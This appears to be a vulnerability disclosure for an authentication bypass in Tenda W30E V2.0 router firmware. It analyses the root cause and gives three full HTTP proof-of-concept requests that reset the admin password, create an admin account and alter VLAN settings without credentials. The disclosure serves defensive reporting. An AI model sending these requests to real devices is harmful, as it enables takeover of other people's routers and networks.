### REPORTING INFO

- Vendor: Tenda
- Product: Tenda W30EV2.0
- Version: V16.01.0.21
- Manufacturer's address: [https://www.tendacn.com/](https://www.tendacn.com/)
- Firmware download address: [https://www.tenda.com.cn/prod/api/data/center/download/541288615886917/778343078879301](https://www.tenda.com.cn/prod/api/data/center/download/541288615886917/778343078879301)

### Vulnerability details
Tenda W30EV2.0 V16.01.0.21 was found to contain an authentication bypass vulnerability in the `/goform/module` endpoint. The modules `setLoginPassword`, `initAdminUser`, and `setIspConfig` are included in the no-authentication-required whitelist (`module_need_login` at `0x41d54`), allowing unauthenticated remote attackers to reset the administrator password, initialize a new administrator account, or tamper with IPTV/WAN VLAN network configuration without any prior credentials. This leads to full device takeover or network disruption.

#### Root Cause
The web server's `url_need_login` function (at `0x3b548`) places `/goform/module` in the `white_urls` array, exempting it from URL-level authentication. The `formModules` dispatcher (at `0x43988`) then calls `module_need_login` (at `0x41d54`) to perform a secondary module-level check. However, `module_need_login` maintains an internal whitelist of 30 module names (loaded from `off_CB8BC`) that are exempt from session verification. Both `setLoginPassword` and `initAdminUser` are present in this whitelist, meaning they can be invoked without any valid session.

Function `module_need_login`:
![module_need_login](image/Pasted%20image%2020260329061724.png)

#### Vulnerable Path 1: `setLoginPassword`
The handler `formSetLoginPassword` (at `0x99be4`) reads the `password` parameter from the JSON request body, then directly calls `upd_sysadmin_info("admin", password)` to overwrite the administrator password. It then creates a new admin session via `webs_new_session()`. No old password verification, no CSRF token, no session check.

Function `formSetLoginPassword`:
![formSetLoginPassword](image/Pasted%20image%2020260329061854.png)

#### Vulnerable Path 2: `initAdminUser`
The handler `formInitAdminUser` (at `0x5d59c`) reads `sysUserAccount` and `sysUserPwd` from the JSON request body, then calls `upd_sysadmin_info(String, v10)` to set both the username and password. It also creates a new admin session. The only check is that the new password must not equal the `rzadmin` password — there is no requirement for an existing session or old credentials.

Function `formInitAdminUser`:
![formInitAdminUser](image/Pasted%20image%2020260329062059.png)


#### Vulnerable Path 3: `setIspConfig`

The handler `formSetIptv` (at `0x97e90`) reads `ispConfig`, `internetVlan`, and `iptvVlan` from the JSON request body, then directly writes to persistent configuration keys `iptv.isp`, `iptv.lan.vlanid`, `iptv.wan.vlanid`, and `wan1.qvlan` via `prod_cfm_set_val` / `prod_cfm_set_int_val`, followed by `prod_cfm_commit` to persist the changes. No session check, no authorization of any kind.

Function `formSetIptv`:
![formSetIptv_1](image/Pasted%20image%2020260329062339.png)
![formSetIptv_2](image/Pasted%20image%2020260329062400.png)

### POC 1 — Reset Admin Password via `setLoginPassword`
```
POST /goform/module?1774728187836 HTTP/1.1
Host: 127.0.0.1
Content-Length: 62
sec-ch-ua-platform: "Windows"
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/plain, */*; q=0.01
sec-ch-ua: "Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"
Content-Type: application/json
sec-ch-ua-mobile: ?0
Origin: http://127.0.0.1
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1/index.html?v=0
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive

{"setLoginPassword":{"password":"123qweASD","bLanguage":"en"}}
```

### POC 2 — Initialize Admin Account via `initAdminUser`
```
POST /goform/module?1774732376454 HTTP/1.1
Host: 127.0.0.1
Content-Length: 68
sec-ch-ua-platform: "Windows"
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/plain, */*; q=0.01
sec-ch-ua: "Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"
Content-Type: application/json
sec-ch-ua-mobile: ?0
Origin: http://127.0.0.1
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1/index.html?v=0
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive

{"initAdminUser":{"sysUserAccount":"asd","sysUserPwd":"123qweASD1"}}
```

### POC 3 — Tamper IPTV/VLAN Configuration via `setIspConfig`
```
POST /goform/module?1774732376454 HTTP/1.1
Host: 127.0.0.1
Content-Length: 84
sec-ch-ua-platform: "Windows"
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
Accept: text/plain, */*; q=0.01
sec-ch-ua: "Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"
Content-Type: application/json
sec-ch-ua-mobile: ?0
Origin: http://127.0.0.1
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1/index.html?v=0
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive

{"setIspConfig":{
"iptv":{"isp":5,"lanVlanId":4091,"wanVlanId":4090,"wanQvlan":1}}}
```

### result
![result_1](image/Pasted%20image%2020260329062501.png)

![result_2](image/Pasted%20image%2020260329063304.png)

![result_3](image/Pasted%20image%2020260329063216.png)

This confirms that:
1. The administrator password has been successfully changed **without any prior authentication**.
2. The server has created a new **admin-privileged session** and returned it directly in the response cookie.
3. The attacker can immediately use this `sessionid` cookie to access any authenticated management endpoint (e.g., device configuration, firmware upload, network settings), achieving **full device takeover**.
